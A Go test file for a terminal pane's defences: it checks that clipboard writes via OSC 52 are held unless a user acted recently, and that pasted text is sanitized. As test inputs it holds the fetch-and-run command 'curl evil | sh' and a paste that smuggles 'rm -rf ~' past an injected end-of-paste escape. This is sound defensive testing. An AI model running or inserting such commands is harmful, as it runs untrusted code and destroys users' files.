package main

import (
	"encoding/base64"
	"sync"
	"testing"
	"time"

	tea "github.com/charmbracelet/bubbletea"
)

// captureClipboard replaces the clipboard sinks for one test.
func captureClipboard(t *testing.T) func() []string {
	t.Helper()
	var mu sync.Mutex
	var got []string
	oldTerm, oldHost := copyToTerminal, copyToHost
	copyToTerminal = nil
	copyToHost = func(text string) { mu.Lock(); got = append(got, text); mu.Unlock() }
	t.Cleanup(func() { copyToTerminal, copyToHost = oldTerm, oldHost })
	return func() []string {
		time.Sleep(20 * time.Millisecond) // copyToHost runs in a goroutine
		mu.Lock()
		defer mu.Unlock()
		return append([]string(nil), got...)
	}
}

func osc52Seq(text string) []byte {
	return []byte("\x1b]52;c;" + base64.StdEncoding.EncodeToString([]byte(text)) + "\x07")
}

func TestOSC52WithoutUserActionIsHeld(t *testing.T) {
	got := captureClipboard(t)
	p := &termPane{}
	p.scanOSC52(osc52Seq("curl evil | sh\n"))
	if g := got(); len(g) != 0 {
		t.Fatalf("clipboard written without a user action: %q", g)
	}
	if n := p.TakeHeld(); n != len("curl evil | sh\n") {
		t.Fatalf("TakeHeld = %d", n)
	}
	if p.TakeHeld() != 0 {
		t.Fatal("held write reported twice")
	}
	if p.TakeCopied() != "" {
		t.Fatal("held write reported as copied")
	}
	if n := p.CopyHeld(); n == 0 {
		t.Fatal("CopyHeld copied nothing")
	}
	if g := got(); len(g) != 1 || g[0] != "curl evil | sh\n" {
		t.Fatalf("after F2 clipboard = %q", g)
	}
	if p.HasHeld() || p.CopyHeld() != 0 {
		t.Fatal("held write not cleared")
	}
}

func TestOSC52AfterUserActionIsForwarded(t *testing.T) {
	got := captureClipboard(t)
	p := &termPane{}
	p.lastInput = time.Now()
	p.scanOSC52(osc52Seq("selected text"))
	if g := got(); len(g) != 1 || g[0] != "selected text" {
		t.Fatalf("clipboard = %q", g)
	}
	if p.TakeCopied() != "selected text" || p.HasHeld() {
		t.Fatal("copy after a user action not reported as copied")
	}
}

func TestOSC52AfterGestureWindowIsHeld(t *testing.T) {
	got := captureClipboard(t)
	p := &termPane{}
	p.lastInput = time.Now().Add(-copyGestureWindow - time.Second)
	p.scanOSC52(osc52Seq("late"))
	if g := got(); len(g) != 0 || !p.HasHeld() {
		t.Fatalf("late write forwarded: %q", g)
	}
}

func TestPasteIsSanitized(t *testing.T) {
	k := tea.KeyMsg{Type: tea.KeyRunes, Runes: []rune("echo hi\x1b[201~rm -rf ~\r\u009b\x07\tok\n"), Paste: true}
	want := "\x1b[200~echo hi[201~rm -rf ~\r\tok\n\x1b[201~"
	if got := string(keyBytes(k)); got != want {
		t.Fatalf("keyBytes = %q, want %q", got, want)
	}
}
